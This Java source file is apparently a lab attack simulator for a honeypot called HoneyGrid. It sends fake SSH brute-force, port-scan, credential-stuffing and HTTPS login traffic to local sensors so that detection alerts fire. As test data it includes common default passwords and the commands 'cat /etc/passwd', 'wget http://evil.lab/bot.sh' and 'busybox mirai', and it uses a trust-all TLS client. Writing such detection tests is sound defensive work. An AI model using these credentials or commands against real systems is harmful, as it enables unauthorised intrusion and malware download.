package com.honeygrid.simulator;

import com.honeygrid.common.TlsContextFactory;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;

import javax.net.ssl.SSLSocketFactory;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStreamWriter;
import java.io.PrintWriter;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.List;

/**
 * SAFE, ISOLATED-LAB-ONLY Attack Simulator for demonstrating HoneyGrid detection rules:
 *  1. SSH Brute Force       -> triggers BRUTE_FORCE alert
 *  2. Multi-Port Scan       -> triggers PORT_SCAN alert
 *  3. Credential Stuffing   -> triggers CREDENTIAL_STUFFING alert across SSH, Telnet, HTTP
 *  4. Malicious Threat-Intel IP over HTTPS/TLS -> triggers HIGH_THREAT_INTEL alert
 *
 * SAFETY GUARDRAIL: Only run against your own local HoneyGrid lab sensors.
 */
public class AttackSimulatorMain {

    private static final Logger LOG = LoggerFactory.getLogger(AttackSimulatorMain.class);

    public static void main(String[] args) throws Exception {
        String sshHost = System.getenv().getOrDefault("SIM_SSH_HOST", "localhost");
        int sshPort = Integer.parseInt(System.getenv().getOrDefault("SIM_SSH_PORT", "2222"));

        String telnetHost = System.getenv().getOrDefault("SIM_TELNET_HOST", "localhost");
        int telnetPort = Integer.parseInt(System.getenv().getOrDefault("SIM_TELNET_PORT", "2323"));

        String httpHost = System.getenv().getOrDefault("SIM_HTTP_HOST", "localhost");
        int httpPort = Integer.parseInt(System.getenv().getOrDefault("SIM_HTTP_PORT", "8080"));

        String httpsHost = System.getenv().getOrDefault("SIM_HTTPS_HOST", "localhost");
        int httpsPort = Integer.parseInt(System.getenv().getOrDefault("SIM_HTTPS_PORT", "8443"));

        String mode = "demo";
        for (int i = 0; i < args.length; i++) {
            if ("--mode".equalsIgnoreCase(args[i]) && i + 1 < args.length) {
                mode = args[++i].toLowerCase();
            } else if ("--host".equalsIgnoreCase(args[i]) && i + 1 < args.length) {
                String h = args[++i];
                sshHost = telnetHost = httpHost = httpsHost = h;
            }
        }

        LOG.info("=============================================================");
        LOG.info(" HoneyGrid Lab Attack Simulator (mode={})", mode);
        LOG.info(" Targets: SSH={}:{}, TELNET={}:{}, HTTP={}:{}, HTTPS={}:{}",
                sshHost, sshPort, telnetHost, telnetPort, httpHost, httpPort, httpsHost, httpsPort);
        LOG.info("=============================================================");

        switch (mode) {
            case "bruteforce" -> runSshBruteForce(sshHost, sshPort, "45.155.205.99");
            case "portscan" -> runPortScan(sshHost, sshPort, telnetHost, telnetPort, httpHost, httpPort, httpsHost, httpsPort, "91.240.118.172");
            case "stuffing" -> runCredentialStuffing(sshHost, sshPort, telnetHost, telnetPort, httpHost, httpPort, "194.26.135.88");
            case "tls" -> runTlsThreatIntelAttack(httpsHost, httpsPort, "185.220.101.42");
            case "continuous" -> {
                while (true) {
                    runFullDemo(sshHost, sshPort, telnetHost, telnetPort, httpHost, httpPort, httpsHost, httpsPort);
                    LOG.info("Waiting 12 seconds before next attack wave...");
                    Thread.sleep(12_000);
                }
            }
            default -> runFullDemo(sshHost, sshPort, telnetHost, telnetPort, httpHost, httpPort, httpsHost, httpsPort);
        }
        LOG.info("Simulation finished.");
    }

    public static void runFullDemo(
            String sshHost, int sshPort,
            String telnetHost, int telnetPort,
            String httpHost, int httpPort,
            String httpsHost, int httpsPort) throws InterruptedException {

        LOG.info("--- [Scenario 1/4] SSH Brute-Force Attack (IP 45.155.205.99) ---");
        runSshBruteForce(sshHost, sshPort, "45.155.205.99");
        Thread.sleep(1500);

        LOG.info("--- [Scenario 2/4] Multi-Port Reconnaissance Scan (IP 91.240.118.172) ---");
        runPortScan(sshHost, sshPort, telnetHost, telnetPort, httpHost, httpPort, httpsHost, httpsPort, "91.240.118.172");
        Thread.sleep(1500);

        LOG.info("--- [Scenario 3/4] Cross-Sensor Credential Stuffing (IP 194.26.135.88) ---");
        runCredentialStuffing(sshHost, sshPort, telnetHost, telnetPort, httpHost, httpPort, "194.26.135.88");
        Thread.sleep(1500);

        LOG.info("--- [Scenario 4/4] Known Tor Exit Node Attack over HTTPS/TLS (IP 185.220.101.42) ---");
        runTlsThreatIntelAttack(httpsHost, httpsPort, "185.220.101.42");
    }

    private static void runSshBruteForce(String host, int port, String simIp) throws InterruptedException {
        List<String[]> creds = List.of(
                new String[]{"root", "123456", "uname -a"},
                new String[]{"root", "toor", "cat /etc/passwd"},
                new String[]{"admin", "admin123", "id"},
                new String[]{"ubuntu", "ubuntu", ""},
                new String[]{"postgres", "postgres", ""},
                new String[]{"root", "password", "wget http://evil.lab/bot.sh"},
                new String[]{"root", "qwerty2026", "ls -la /root"}
        );
        for (String[] c : creds) {
            sendSshAttempt(host, port, simIp, c[0], c[1], c[2]);
            Thread.sleep(350);
        }
    }

    private static void runPortScan(
            String sshHost, int sshPort,
            String telnetHost, int telnetPort,
            String httpHost, int httpPort,
            String httpsHost, int httpsPort,
            String simIp) throws InterruptedException {
        sendRawProbe(sshHost, sshPort, "SIM_IP:" + simIp + "\n");
        Thread.sleep(250);
        sendRawProbe(telnetHost, telnetPort, "SIM_IP:" + simIp + "\n");
        Thread.sleep(250);
        sendHttpRequest(httpHost, httpPort, false, simIp, "GET", "/robots.txt", null, null);
        Thread.sleep(250);
        sendHttpRequest(httpsHost, httpsPort, true, simIp, "GET", "/admin", null, null);
    }

    private static void runCredentialStuffing(
            String sshHost, int sshPort,
            String telnetHost, int telnetPort,
            String httpHost, int httpPort,
            String simIp) throws InterruptedException {
        String leakedUser = "admin";
        String leakedPass = "P@ssw0rd2026";
        sendSshAttempt(sshHost, sshPort, simIp, leakedUser, leakedPass, "whoami");
        Thread.sleep(400);
        sendTelnetAttempt(telnetHost, telnetPort, simIp, leakedUser, leakedPass, "busybox mirai");
        Thread.sleep(400);
        sendHttpRequest(httpHost, httpPort, false, simIp, "POST", "/admin/login", leakedUser, leakedPass);
    }

    private static void runTlsThreatIntelAttack(String host, int port, String simIp) throws InterruptedException {
        sendHttpRequest(host, port, true, simIp, "GET", "/admin/login", null, null);
        Thread.sleep(350);
        sendHttpRequest(host, port, true, simIp, "POST", "/admin/login", "superadmin", "Winter2026!");
        Thread.sleep(350);
        sendHttpRequest(host, port, true, simIp, "POST", "/admin/login", "root", "Admin@123");
    }

    private static void sendSshAttempt(String host, int port, String simIp, String user, String pass, String cmd) {
        try (Socket socket = new Socket()) {
            socket.connect(new InetSocketAddress(host, port), 3000);
            socket.setSoTimeout(3000);
            BufferedReader in = new BufferedReader(new InputStreamReader(socket.getInputStream(), StandardCharsets.UTF_8));
            PrintWriter out = new PrintWriter(new OutputStreamWriter(socket.getOutputStream(), StandardCharsets.UTF_8), true);

            String banner = in.readLine();
            LOG.info("[SIM -> SSH {}:{}] Connected (banner={})", host, port, banner);
            out.println("SIM_IP:" + simIp);
            out.println(user);
            out.println(pass);
            if (cmd != null && !cmd.isEmpty()) {
                out.println(cmd);
            }
            String resp = in.readLine();
            if (resp != null && resp.toLowerCase().contains("blocked")) {
                LOG.warn("[SIM -> SSH] Blocked by HoneyGrid Active Defense! ({})", resp);
            }
        } catch (Exception e) {
            LOG.warn("[SIM -> SSH {}:{}] Failed/Refused: {}", host, port, e.getMessage());
        }
    }

    private static void sendTelnetAttempt(String host, int port, String simIp, String user, String pass, String cmd) {
        try (Socket socket = new Socket()) {
            socket.connect(new InetSocketAddress(host, port), 3000);
            socket.setSoTimeout(3000);
            BufferedReader in = new BufferedReader(new InputStreamReader(socket.getInputStream(), StandardCharsets.UTF_8));
            PrintWriter out = new PrintWriter(new OutputStreamWriter(socket.getOutputStream(), StandardCharsets.UTF_8), true);

            in.readLine();
            out.println("SIM_IP:" + simIp);
            out.println(user);
            out.println(pass);
            if (cmd != null && !cmd.isEmpty()) {
                out.println(cmd);
            }
            LOG.info("[SIM -> TELNET {}:{}] Sent {}:{} (simIp={})", host, port, user, pass, simIp);
        } catch (Exception e) {
            LOG.warn("[SIM -> TELNET {}:{}] Failed/Refused: {}", host, port, e.getMessage());
        }
    }

    private static void sendRawProbe(String host, int port, String payload) {
        try (Socket socket = new Socket()) {
            socket.connect(new InetSocketAddress(host, port), 3000);
            PrintWriter out = new PrintWriter(new OutputStreamWriter(socket.getOutputStream(), StandardCharsets.UTF_8), true);
            out.print(payload);
            out.flush();
            LOG.info("[SIM -> PROBE {}:{}] Port probe sent", host, port);
        } catch (Exception e) {
            LOG.warn("[SIM -> PROBE {}:{}] Failed/Refused: {}", host, port, e.getMessage());
        }
    }

    private static void sendHttpRequest(
            String host, int port, boolean tls, String simIp,
            String method, String path, String user, String pass) {
        try (Socket socket = createSocket(host, port, tls)) {
            socket.setSoTimeout(3000);
            PrintWriter out = new PrintWriter(new OutputStreamWriter(socket.getOutputStream(), StandardCharsets.UTF_8), true);
            BufferedReader in = new BufferedReader(new InputStreamReader(socket.getInputStream(), StandardCharsets.UTF_8));

            String body = "";
            if ("POST".equalsIgnoreCase(method) && user != null) {
                body = "username=" + URLEncoder.encode(user, StandardCharsets.UTF_8)
                        + "&password=" + URLEncoder.encode(pass == null ? "" : pass, StandardCharsets.UTF_8);
            }

            out.print(method + " " + path + " HTTP/1.1\r\n");
            out.print("Host: " + host + ":" + port + "\r\n");
            out.print("User-Agent: HoneyGrid-Lab-Scanner/1.0\r\n");
            out.print("X-Forwarded-For: " + simIp + "\r\n");
            if (!body.isEmpty()) {
                out.print("Content-Type: application/x-www-form-urlencoded\r\n");
                out.print("Content-Length: " + body.getBytes(StandardCharsets.UTF_8).length + "\r\n");
            }
            out.print("Connection: close\r\n\r\n");
            if (!body.isEmpty()) {
                out.print(body);
            }
            out.flush();

            String statusLine = in.readLine();
            LOG.info("[SIM -> {} {}:{}] {} {} (simIp={}) -> {}",
                    tls ? "HTTPS/TLS" : "HTTP", host, port, method, path, simIp, statusLine);
        } catch (Exception e) {
            LOG.warn("[SIM -> {} {}:{}] Failed/Refused: {}", tls ? "HTTPS/TLS" : "HTTP", host, port, e.getMessage());
        }
    }

    private static Socket createSocket(String host, int port, boolean tls) throws Exception {
        if (tls) {
            SSLSocketFactory factory = TlsContextFactory.createLabTrustAllClientFactory();
            Socket s = factory.createSocket();
            s.connect(new InetSocketAddress(host, port), 3000);
            return s;
        }
        Socket s = new Socket();
        s.connect(new InetSocketAddress(host, port), 3000);
        return s;
    }
}
